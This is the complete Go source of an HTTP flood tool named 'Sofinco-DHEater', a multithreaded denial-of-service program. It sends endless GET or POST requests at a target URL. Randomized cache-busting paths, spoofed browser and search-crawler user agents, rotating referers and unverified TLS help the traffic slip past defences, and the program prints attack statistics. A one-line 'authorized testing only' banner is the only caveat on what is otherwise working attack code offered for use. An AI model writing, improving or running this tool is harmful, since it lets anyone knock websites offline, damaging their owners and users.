/*
Sofinco-DHEater HTTP Flood Component
Original: LeeOn123
Enhanced by: Sofinco (@levouinse)
Repository: https://github.com/levouinse/sofinco-dheater

Production-ready HTTP flood tool with advanced features
*/
package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

var (
	host      = ""
	port      = "80"
	page      = ""
	mode      = ""
	abcd      = "asdfghjklqwertyuiopzxcvbnmASDFGHJKLQWERTYUIOPZXCVBNM"
	start     = make(chan bool)
	
	// Statistics
	totalRequests   uint64
	successRequests uint64
	failedRequests  uint64
	totalBytes      uint64
	statsLock       sync.Mutex
	
	acceptall = []string{
		"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
		"Accept-Encoding: gzip, deflate, br\r\n",
		"Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
		"Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Charset: iso-8859-1\r\nAccept-Encoding: gzip\r\n",
		"Accept: application/xml,application/xhtml+xml,text/html;q=0.9, text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
		"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
		"Accept: image/jpeg, application/x-ms-application, image/gif, application/xaml+xml, image/pjpeg, application/x-ms-xbap, application/x-shockwave-flash, application/msword, */*\r\nAccept-Language: en-US,en;q=0.5\r\n",
		"Accept: text/html, application/xhtml+xml, image/jxr, */*\r\nAccept-Encoding: gzip\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
		"Accept: text/html, application/xml;q=0.9, application/xhtml+xml, image/png, image/webp, image/jpeg, image/gif, image/x-xbitmap, */*;q=0.1\r\nAccept-Encoding: gzip\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
		"Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\n",
		"Accept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
		"Accept: text/html, application/xhtml+xml\r\n",
		"Accept-Language: en-US,en;q=0.5\r\n",
		"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\n",
		"Accept: text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
	}
	
	key     string
	choice  = []string{"Macintosh", "Windows", "X11"}
	choice2 = []string{"68K", "PPC", "Intel Mac OS X"}
	choice3 = []string{"Win3.11", "WinNT3.51", "WinNT4.0", "Windows NT 5.0", "Windows NT 5.1", "Windows NT 5.2", "Windows NT 6.0", "Windows NT 6.1", "Windows NT 6.2", "Win 9x 4.90", "WindowsCE", "Windows XP", "Windows 7", "Windows 8", "Windows NT 10.0; Win64; x64", "Windows NT 11.0; Win64; x64"}
	choice4 = []string{"Linux i686", "Linux x86_64", "Linux aarch64"}
	choice5 = []string{"chrome", "firefox", "safari", "edge", "spider", "ie"}
	choice6 = []string{".NET CLR", "SV1", "Tablet PC", "Win64; IA64", "Win64; x64", "WOW64"}
	
	spider = []string{
		"AdsBot-Google ( http://www.google.com/adsbot.html)",
		"Baiduspider ( http://www.baidu.com/search/spider.htm)",
		"FeedFetcher-Google; ( http://www.google.com/feedfetcher.html)",
		"Googlebot/2.1 ( http://www.googlebot.com/bot.html)",
		"Googlebot-Image/1.0",
		"Googlebot-News",
		"Googlebot-Video/1.0",
		"Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
		"Mozilla/5.0 (compatible; Yahoo! Slurp; http://help.yahoo.com/help/us/ysearch/slurp)",
	}
	
	referers = []string{
		"https://www.google.com/search?q=",
		"https://check-host.net/",
		"https://www.facebook.com/",
		"https://www.youtube.com/",
		"https://www.bing.com/search?q=",
		"https://r.search.yahoo.com/",
		"https://www.reddit.com/",
		"https://twitter.com/search?q=",
		"https://www.instagram.com/",
		"https://www.linkedin.com/search/results/all/?keywords=",
		"https://www.pinterest.com/search/pins/?q=",
		"https://www.amazon.com/s?k=",
		"https://www.ebay.com/sch/i.html?_nkw=",
		"https://duckduckgo.com/?q=",
		"https://www.baidu.com/s?wd=",
		"https://yandex.com/search/?text=",
	}
)

func init() {
	rand.Seed(time.Now().UnixNano())
}

func getuseragent() string {
	platform := choice[rand.Intn(len(choice))]
	var os string
	
	if platform == "Macintosh" {
		os = choice2[rand.Intn(len(choice2))]
	} else if platform == "Windows" {
		os = choice3[rand.Intn(len(choice3))]
	} else if platform == "X11" {
		os = choice4[rand.Intn(len(choice4))]
	}
	
	browser := choice5[rand.Intn(len(choice5))]
	
	switch browser {
	case "chrome":
		webkit := strconv.Itoa(rand.Intn(100) + 500)
		version := strconv.Itoa(rand.Intn(30) + 90) + ".0." + strconv.Itoa(rand.Intn(9999)) + "." + strconv.Itoa(rand.Intn(999))
		return "Mozilla/5.0 (" + os + ") AppleWebKit/" + webkit + ".0 (KHTML, like Gecko) Chrome/" + version + " Safari/" + webkit
	case "firefox":
		version := strconv.Itoa(rand.Intn(30) + 90) + ".0"
		return "Mozilla/5.0 (" + os + "; rv:" + version + ") Gecko/20100101 Firefox/" + version
	case "safari":
		webkit := strconv.Itoa(rand.Intn(100) + 600)
		version := strconv.Itoa(rand.Intn(5) + 13) + "." + strconv.Itoa(rand.Intn(10))
		return "Mozilla/5.0 (" + os + ") AppleWebKit/" + webkit + ".1.15 (KHTML, like Gecko) Version/" + version + " Safari/" + webkit + ".1.15"
	case "edge":
		version := strconv.Itoa(rand.Intn(30) + 90) + ".0." + strconv.Itoa(rand.Intn(9999)) + "." + strconv.Itoa(rand.Intn(999))
		return "Mozilla/5.0 (" + os + ") AppleWebKit/537.36 (KHTML, like Gecko) Chrome/" + version + " Edg/" + version
	case "ie":
		version := strconv.Itoa(rand.Intn(4) + 9) + ".0"
		engine := strconv.Itoa(rand.Intn(3) + 5) + ".0"
		token := ""
		if rand.Intn(2) == 1 {
			token = choice6[rand.Intn(len(choice6))] + "; "
		}
		return "Mozilla/5.0 (compatible; MSIE " + version + "; " + os + "; " + token + "Trident/" + engine + ")"
	default:
		return spider[rand.Intn(len(spider))]
	}
}

func contain(char string, x string) bool {
	return strings.Contains(char, x)
}

func printStats() {
	ticker := time.NewTicker(5 * time.Second)
	defer ticker.Stop()
	
	startTime := time.Now()
	
	for range ticker.C {
		elapsed := time.Since(startTime).Seconds()
		total := atomic.LoadUint64(&totalRequests)
		success := atomic.LoadUint64(&successRequests)
		failed := atomic.LoadUint64(&failedRequests)
		bytes := atomic.LoadUint64(&totalBytes)
		
		rps := float64(total) / elapsed
		mbps := float64(bytes) / elapsed / 1024 / 1024
		
		fmt.Printf("\r[Stats] Total: %d | Success: %d | Failed: %d | RPS: %.2f | Speed: %.2f MB/s", 
			total, success, failed, rps, mbps)
	}
}

func flood() {
	addr := host + ":" + port
	customHeader := ""
	
	// Load custom headers if provided
	if os.Args[5] != "nil" {
		fi, err := os.Open(os.Args[5])
		if err == nil {
			defer fi.Close()
			br := bufio.NewReader(fi)
			for {
				line, _, err := br.ReadLine()
				if err == io.EOF {
					break
				}
				customHeader += string(line) + "\r\n"
			}
		}
	}
	
	<-start
	
	for {
		var conn net.Conn
		var err error
		
		// Connection with timeout
		dialer := &net.Dialer{
			Timeout:   10 * time.Second,
			KeepAlive: 30 * time.Second,
		}
		
		if port == "443" {
			cfg := &tls.Config{
				InsecureSkipVerify: true,
				ServerName:         host,
				MinVersion:         tls.VersionTLS10,
				MaxVersion:         tls.VersionTLS13,
			}
			conn, err = tls.DialWithDialer(dialer, "tcp", addr, cfg)
		} else {
			conn, err = dialer.Dial("tcp", addr)
		}
		
		if err != nil {
			atomic.AddUint64(&failedRequests, 1)
			time.Sleep(time.Millisecond * 100)
			continue
		}
		
		// Set connection deadline
		conn.SetDeadline(time.Now().Add(30 * time.Second))
		
		// Send multiple requests per connection
		requestsSent := 0
		for i := 0; i < 100; i++ {
			var request string
			
			if mode == "get" {
				randomPath := page + key + strconv.Itoa(rand.Intn(2147483647))
				for j := 0; j < 4; j++ {
					randomPath += string(abcd[rand.Intn(len(abcd))])
				}
				
				request = "GET " + randomPath + " HTTP/1.1\r\n"
				request += "Host: " + host + "\r\n"
				
				if customHeader != "" {
					request += customHeader
				} else {
					request += "Connection: Keep-Alive\r\n"
					request += "Cache-Control: max-age=0\r\n"
					request += "User-Agent: " + getuseragent() + "\r\n"
					request += acceptall[rand.Intn(len(acceptall))]
					request += "Referer: " + referers[rand.Intn(len(referers))] + randomPath + "\r\n"
				}
				request += "\r\n"
			} else if mode == "post" {
				data := "data=" + strconv.Itoa(rand.Intn(2147483647))
				
				request = "POST " + page + " HTTP/1.1\r\n"
				request += "Host: " + host + "\r\n"
				
				if customHeader != "" {
					request += customHeader
				} else {
					request += "Connection: Keep-Alive\r\n"
					request += "Content-Type: application/x-www-form-urlencoded\r\n"
					request += "Content-Length: " + strconv.Itoa(len(data)) + "\r\n"
					request += "User-Agent: " + getuseragent() + "\r\n"
					request += "Accept-Encoding: gzip, deflate\r\n"
				}
				request += "\r\n" + data
			}
			
			n, err := conn.Write([]byte(request))
			if err != nil {
				break
			}
			
			atomic.AddUint64(&totalBytes, uint64(n))
			requestsSent++
			atomic.AddUint64(&totalRequests, 1)
		}
		
		if requestsSent > 0 {
			atomic.AddUint64(&successRequests, uint64(requestsSent))
		}
		
		conn.Close()
	}
}

func main() {
	fmt.Println("\r\n╔═══════════════════════════════════════════════════════════════╗")
	fmt.Println("║           Sofinco-DHEater HTTP Flood v2.0                    ║")
	fmt.Println("║                                                               ║")
	fmt.Println("║  Author: Sofinco (@levouinse)                                 ║")
	fmt.Println("║  Repo: github.com/levouinse/sofinco-dheater                   ║")
	fmt.Println("║                                                               ║")
	fmt.Println("║  ⚠️  FOR AUTHORIZED TESTING ONLY ⚠️                           ║")
	fmt.Println("╚═══════════════════════════════════════════════════════════════╝")
	fmt.Println()
	
	if len(os.Args) != 6 {
		fmt.Println("Usage:")
		fmt.Println("  ", os.Args[0], "<url> <threads> <get/post> <seconds> <header.txt/nil>")
		fmt.Println()
		fmt.Println("Examples:")
		fmt.Println("  ", os.Args[0], "https://example.com 1000 get 60 nil")
		fmt.Println("  ", os.Args[0], "https://example.com 500 post 30 header.txt")
		fmt.Println()
		fmt.Println("Note: Run 'ulimit -n 999999' on Linux before starting")
		os.Exit(1)
	}
	
	u, err := url.Parse(os.Args[1])
	if err != nil {
		fmt.Println("Error: Invalid URL")
		os.Exit(1)
	}
	
	tmp := strings.Split(u.Host, ":")
	host = tmp[0]
	
	if u.Scheme == "https" {
		port = "443"
	} else {
		port = u.Port()
	}
	
	if port == "" {
		port = "80"
	}
	
	page = u.Path
	if page == "" {
		page = "/"
	}
	
	if os.Args[3] != "get" && os.Args[3] != "post" {
		fmt.Println("Error: Mode must be 'get' or 'post'")
		os.Exit(1)
	}
	mode = os.Args[3]
	
	threads, err := strconv.Atoi(os.Args[2])
	if err != nil || threads <= 0 {
		fmt.Println("Error: Threads must be a positive integer")
		os.Exit(1)
	}
	
	limit, err := strconv.Atoi(os.Args[4])
	if err != nil || limit <= 0 {
		fmt.Println("Error: Duration must be a positive integer")
		os.Exit(1)
	}
	
	if contain(page, "?") {
		key = "&"
	} else {
		key = "?"
	}
	
	fmt.Printf("Target: %s://%s:%s%s\n", u.Scheme, host, port, page)
	fmt.Printf("Threads: %d\n", threads)
	fmt.Printf("Mode: %s\n", strings.ToUpper(mode))
	fmt.Printf("Duration: %d seconds\n", limit)
	fmt.Printf("Headers: %s\n", os.Args[5])
	fmt.Println()
	
	// Start threads
	fmt.Print("Initializing threads...")
	for i := 0; i < threads; i++ {
		go flood()
		if (i+1)%100 == 0 {
			fmt.Printf("\rInitializing threads... %d/%d", i+1, threads)
		}
	}
	fmt.Printf("\rInitializing threads... %d/%d ✓\n", threads, threads)
	
	fmt.Println()
	fmt.Println("Press Enter to start attack...")
	bufio.NewReader(os.Stdin).ReadString('\n')
	
	fmt.Printf("\n🚀 Attack started! Duration: %d seconds\n\n", limit)
	
	// Start statistics printer
	go printStats()
	
	// Start attack
	close(start)
	
	// Wait for duration
	time.Sleep(time.Duration(limit) * time.Second)
	
	// Print final stats
	fmt.Println("\n\n✓ Attack completed!")
	fmt.Printf("Total Requests: %d\n", atomic.LoadUint64(&totalRequests))
	fmt.Printf("Successful: %d\n", atomic.LoadUint64(&successRequests))
	fmt.Printf("Failed: %d\n", atomic.LoadUint64(&failedRequests))
	fmt.Printf("Total Data Sent: %.2f MB\n", float64(atomic.LoadUint64(&totalBytes))/1024/1024)
	
	os.Exit(0)
}
